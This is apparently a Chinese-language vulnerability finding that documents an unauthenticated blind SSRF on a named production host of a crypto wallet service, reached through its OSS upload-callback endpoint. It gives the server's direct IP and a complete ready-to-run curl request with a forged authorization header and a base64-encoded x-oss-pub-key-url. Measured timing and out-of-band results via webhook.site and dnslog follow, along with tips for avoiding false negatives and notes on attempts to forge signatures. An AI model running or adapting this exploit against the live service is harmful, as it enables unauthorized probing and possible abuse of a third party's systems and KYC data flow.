# s1.mathwallet.org /apiTools/ossUploadCallback —— 无鉴权盲 SSRF（已实测回连）

## 0. 一句话
`POST /index.php` + `X-Rewrite-URL: /apiTools/ossUploadCallback`，同时带 **authorization** 与 **x-oss-pub-key-url**（后者=base64(url)）时，服务端会把该 URL 当 OSS 回调公钥地址**真实取回**；取回内容不回显（回显只有请求体反射），但可用「第三方回调端点实收入站」或「不可路由地址 ~10.3s 挂起」判定。

## 1. 前置
- s1.mathwallet.org 可达（直连 47.251.10.66:80；经平台代理会落另一后端且回 502，优先 `--noproxy '*'`）
- 无需账号 / Cookie / 签名；两枚头均可自设（authorization 任意 base64 即可过「头存在性门」）
- 需要一个可观测端点：webhook.site 匿名 token（`POST https://webhook.site/token` → uuid；读请求 `GET /token/<uuid>/requests?api_key=<uuid>`，注意 api-key 走 **query**，走 header 会 401）或 dnslog.cn（`getdomain.php` + cookie → `getrecords.php`，中国境内可达）

## 2. 请求
```bash
TOKEN=<webhook-uuid>; TAG=mw$(date +%s)
curl -sS --noproxy '*' -D - -o /dev/null -m 30 \
  -H 'Host: s1.mathwallet.org' \
  -H 'X-Rewrite-URL: /apiTools/ossUploadCallback' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'authorization: Zm9yZ2VkLXNpZ25hdHVyZQ==' \
  -H "x-oss-pub-key-url: $(printf 'https://webhook.site/%s/%s' "$TOKEN" "$TAG" | base64 -w0)" \
  --data "filename=kycPhotos%2F$TAG.txt&size=1&mimeType=text%2Fplain&height=1&width=1" \
  http://47.251.10.66/index.php
```

## 3. 判据矩阵（实测）
| x-oss-pub-key-url 指向 | 状态 | 耗时 | 正文 | 结论 |
|---|---|---|---|---|
| http://192.0.2.1/（TEST-NET，不可路由） | 200 | **10.348s** | 93B（请求体反射） | TCP 连接挂起 ⇒ 确有出向连接 |
| http://<tag>.dnslog.cn/ | 200 | 1.839s | 93B | dnslog 收到目标侧解析 |
| https://webhook.site/<token>/<tag> | 200 | 1.066s | 93B | webhook.site 收到 GET |
| 自控 RSA 公钥 URL + 自签 authorization | 200 | 0.881s | 92B（=请求体） | 第二次 GET 到公钥 URL |

入站特征：`ip=47.251.42.145`（AS45102 Alibaba US，s1 出向 NAT）、`user_agent=null`、`headers` 仅 `accept:*/*` 与 `host`；与本地自测（UA curl、China Telecom 源）可清晰区分。

## 4. 常见坑
- 只测「127.0.0.1 开/闭端口」会得出**假阴性**：回环 RST 与 connect 成功在客户端耗时几乎相同（实测 0.181 vs 0.182s）。必须用「可路由不可达（挂起）vs 可路由可达（实收）」这一对。
- 正文 93B 不是错误提示，而是请求体原文回显（长度随 body 变），别把「有正文」误判成验签失败/成功。
- 缺任一头的表单恒 403/0B；两枚头齐了才 200。

## 5. 边界
- 取回内容不回显；能发起的只是 GET、无自定义 UA/Referer，不能直接读内网响应（盲）。
- 自控公钥 + 自签 authorization 会被静默受理（无验签错误文案），但回调前后 `/apiVpos/getVposList`、`/apiVpos/getVpos?ID=10` 的 sha256 逐字节不变，KYC 落地面无可回读接口 ⇒ 「伪造签名落地业务」仍是嫌疑，未坐实。